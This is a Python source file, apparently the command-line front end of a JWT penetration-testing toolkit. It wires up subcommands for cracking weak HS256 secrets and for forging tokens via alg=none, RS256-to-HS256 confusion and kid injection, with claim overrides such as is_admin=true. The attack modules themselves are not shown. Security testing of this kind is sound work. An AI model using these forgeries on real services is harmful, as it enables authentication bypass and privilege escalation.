#!/usr/bin/env python3
"""
JWTKit — a focused JWT security testing toolkit.

Subcommands:
    decode    <token>                          — inspect a token's header/payload
    crack     <token> [--wordlist] [--bruteforce] — recover a weak HS256 secret
    none      <token>                           — generate alg=none bypass candidates
    confusion <token> <public_key_file> [--set k=v ...] — RS256->HS256 confusion attack
    kid       <token> [--set k=v ...]           — generate kid-injection candidates
    expired   <token> <secret>                  — build an expired-but-validly-signed token
    demo                                         — generate sample tokens/keys and run +
                                                    verify every attack automatically, no
                                                    token or live target needed

Each subcommand that produces forged tokens prints them for you to send
yourself (e.g. with curl, or pasted into Burp Repeater) — JWTKit builds
the attack payloads; whether a given target is actually vulnerable
depends on sending them and checking the real response, same as it would
testing by hand.
"""

import argparse
import json
import os
import sys

from core import decoder
from attacks import none_alg, weak_secret, alg_confusion, kid_injection, expired_token
import demo as demo_module

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_WORDLIST = os.path.join(SCRIPT_DIR, "wordlists", "common_jwt_secrets.txt")


def apply_claim_overrides(payload: dict, overrides: list[str]) -> dict:
    """
    Applies --set KEY=VALUE overrides to a decoded payload, e.g.
    --set is_admin=true --set role=\"admin\" --set uid=1

    VALUE is parsed as JSON so booleans/numbers/strings/null all come out
    as the right Python type (matching how they'd be encoded in the
    token) rather than everything becoming the literal string "true".
    Falls back to a raw string only if it isn't valid JSON (e.g. an
    unquoted bareword), so --set role=admin still works as a convenience.
    """
    payload = dict(payload)
    for item in overrides:
        if "=" not in item:
            raise ValueError(f"--set expects KEY=VALUE, got: {item!r}")
        key, raw_value = item.split("=", 1)
        try:
            value = json.loads(raw_value)
        except json.JSONDecodeError:
            value = raw_value
        payload[key] = value
    return payload


def cmd_decode(args):
    print(decoder.pretty_print(args.token))


def cmd_crack(args):
    if args.bruteforce:
        print(f"[*] Brute forcing up to {args.max_length} characters (charset: {args.charset})...")
        result = weak_secret.crack_with_bruteforce(args.token, args.charset, args.max_length)
    else:
        wordlist = weak_secret.load_wordlist(args.wordlist)
        print(f"[*] Trying {len(wordlist)} candidate secrets from {args.wordlist}...")
        result = weak_secret.crack_with_wordlist(args.token, wordlist)

    if result is not None:
        print(f"[+] SECRET FOUND: {result!r}")
    else:
        print("[-] No match found.")


def cmd_none(args):
    candidates = none_alg.generate_candidates(args.token)
    print(f"[*] Generated {len(candidates)} alg=none candidate(s):\n")
    for desc, token in candidates:
        print(f"  # {desc}")
        print(f"  {token}\n")


def cmd_confusion(args):
    decoded = decoder.decode(args.token)
    payload = apply_claim_overrides(decoded["payload"], args.set)
    with open(args.public_key_file) as f:
        public_key = f.read()
    forged = alg_confusion.forge_hs256_using_rsa_public_key(decoded["header"], payload, public_key)
    print("[*] Forged HS256 token using the RSA public key as the HMAC secret:\n")
    print(forged)
    if args.set:
        print(f"\n[*] Payload claims overridden: {', '.join(args.set)}")
    print("\n[*] This only works if the target's verification code accepts the")
    print("    algorithm from the token's own header rather than pinning one.")


def cmd_kid(args):
    decoded = decoder.decode(args.token)
    payload = apply_claim_overrides(decoded["payload"], args.set)
    candidates = kid_injection.generate_candidates(decoded["header"], payload, args.secret)
    print(f"[*] Generated {len(candidates)} kid-injection candidate(s):\n")
    for desc, token in candidates:
        print(f"  # {desc}")
        print(f"  {token}\n")


def cmd_expired(args):
    decoded = decoder.decode(args.token)
    forged = expired_token.build_expired_token(decoded["header"], decoded["payload"], args.secret, args.expired_by)
    print(f"[*] Built a token with exp set {args.expired_by}s in the past, validly signed:\n")
    print(forged)


def cmd_demo(args):
    print("[*] Generating sample tokens/keys and running every attack automatically...\n")
    results, seed = demo_module.run_demo(seed=args.seed)
    for check in results:
        status = "PASS" if check.passed else "FAIL"
        print(f"  [{status}] {check.name}")
        print(f"         {check.detail}\n")

    passed = sum(1 for c in results if c.passed)
    print(f"[*] {passed}/{len(results)} checks passed.")
    print(f"[*] Seed: {seed}  (rerun with --seed {seed} to reproduce these exact samples)")
    if passed != len(results):
        sys.exit(1)


def main():
    parser = argparse.ArgumentParser(description="JWTKit — JWT security testing toolkit")
    sub = parser.add_subparsers(dest="command", required=True)

    p_decode = sub.add_parser("decode", help="Inspect a token's header/payload")
    p_decode.add_argument("token")
    p_decode.set_defaults(func=cmd_decode)

    p_crack = sub.add_parser("crack", help="Recover a weak HS256 secret")
    p_crack.add_argument("token")
    p_crack.add_argument("--wordlist", default=DEFAULT_WORDLIST,
                          help="Path to a wordlist file (default: the bundled common_jwt_secrets.txt, "
                               "resolved relative to jwtkit.py regardless of your current directory)")
    p_crack.add_argument("--bruteforce", action="store_true")
    p_crack.add_argument("--charset", default="abcdefghijklmnopqrstuvwxyz0123456789")
    p_crack.add_argument("--max-length", type=int, default=4, dest="max_length")
    p_crack.set_defaults(func=cmd_crack)

    p_none = sub.add_parser("none", help="Generate alg=none bypass candidates")
    p_none.add_argument("token")
    p_none.set_defaults(func=cmd_none)

    p_confusion = sub.add_parser("confusion", help="RS256->HS256 algorithm confusion attack")
    p_confusion.add_argument("token")
    p_confusion.add_argument("public_key_file")
    p_confusion.add_argument("--set", action="append", default=[], metavar="KEY=VALUE",
                              help="Override a payload claim before forging, e.g. --set is_admin=true "
                                   "(repeatable; VALUE is parsed as JSON so true/1/\"str\" all work)")
    p_confusion.set_defaults(func=cmd_confusion)

    p_kid = sub.add_parser("kid", help="Generate kid-injection candidates")
    p_kid.add_argument("token")
    p_kid.add_argument("--secret", default="", help="Secret to sign candidates with (default: empty string)")
    p_kid.add_argument("--set", action="append", default=[], metavar="KEY=VALUE",
                        help="Override a payload claim before forging, e.g. --set is_admin=true "
                             "(repeatable; VALUE is parsed as JSON so true/1/\"str\" all work)")
    p_kid.set_defaults(func=cmd_kid)

    p_expired = sub.add_parser("expired", help="Build a validly-signed but expired token")
    p_expired.add_argument("token")
    p_expired.add_argument("secret")
    p_expired.add_argument("--expired-by", type=int, default=3600, dest="expired_by")
    p_expired.set_defaults(func=cmd_expired)

    p_demo = sub.add_parser("demo", help="Generate sample tokens/keys and run + verify every attack automatically")
    p_demo.add_argument("--seed", type=int, default=None,
                         help="Reproduce a specific run's samples exactly (printed at the end of every run)")
    p_demo.set_defaults(func=cmd_demo)

    args = parser.parse_args()
    try:
        args.func(args)
    except FileNotFoundError as e:
        print(f"[!] File not found: {e.filename}", file=sys.stderr)
        sys.exit(1)
    except ValueError as e:
        print(f"[!] Error: {e}", file=sys.stderr)
        sys.exit(1)
    except Exception as e:
        print(f"[!] Unexpected error: {e}", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
